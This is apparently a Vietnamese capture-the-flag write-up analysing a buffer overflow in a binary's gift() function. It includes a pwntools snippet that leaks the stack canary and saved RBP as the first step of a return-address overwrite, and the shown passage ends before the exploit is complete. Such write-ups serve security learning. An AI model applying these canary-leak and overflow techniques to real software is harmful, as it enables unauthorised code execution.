# Phân tích code

<img width="638" height="467" alt="Screenshot 2026-12-20 222905" src="https://github.com/user-attachments/assets/bb1158b0-b81c-4834-b361-ececbf6d9116" />

- Hàm main sẽ gọi hàm gift()
- Khi vào hàm gift() thì ngay lập tức em thấy rõ ngay lỗi Buffer Overflow. Em kiểm tra thì không thấy trong file binary không có hàm nào để lấy shell hay in ra flag.
- Vì chỉ có 2 lần read nên lần đầu tiên em sẽ dùng để leak canary, lần thứ 2 sẽ dùng để ghi đè saved-rip

# Lớp bảo vệ
<img width="1060" height="217" alt="Screenshot 2026-12-20 234257" src="https://github.com/user-attachments/assets/71442bd4-1a1d-40d0-bb79-643a19e118a9" />

- Do là PIE bật nên em định là khi leak canary sẽ leak luôn cả saved-rip của hàm gift() để lấy địa chỉ binary. Rồi ở lần read thứ 2 em sẽ return về hàm main() để chạy lại hàm gift() tiếp tục exploit

# Khai thác
### Leak Canary
'''
// LEAK CANARY
payload = b'A'*25
p.sendafter(b'> ',payload)
p.recvuntil(b'A'*25)

canary = u64(b'\x00' + p.recv(7))
saved_rbp = u64(p.recv(6)+b'\x00\x00')
log.info("CANARY: " + hex(canary))
log.info("LEAK SAVED RBP: " + hex(saved_rbp))
main = saved_rbp + 0x28
'''
<img width="1477" height="416" alt="Screenshot 2026-12-21 011228" src="https://github.com/user-attachments/assets/58b3684f-0c80-4dc6-9f82-9edbf0c75d97" />

- Sau khi leak canary thì em thấy là hàm puts() nó chỉ in ra được tới 6 byte của saved-rbp. Vì lúc này không có cách leak được saved-rip                                  
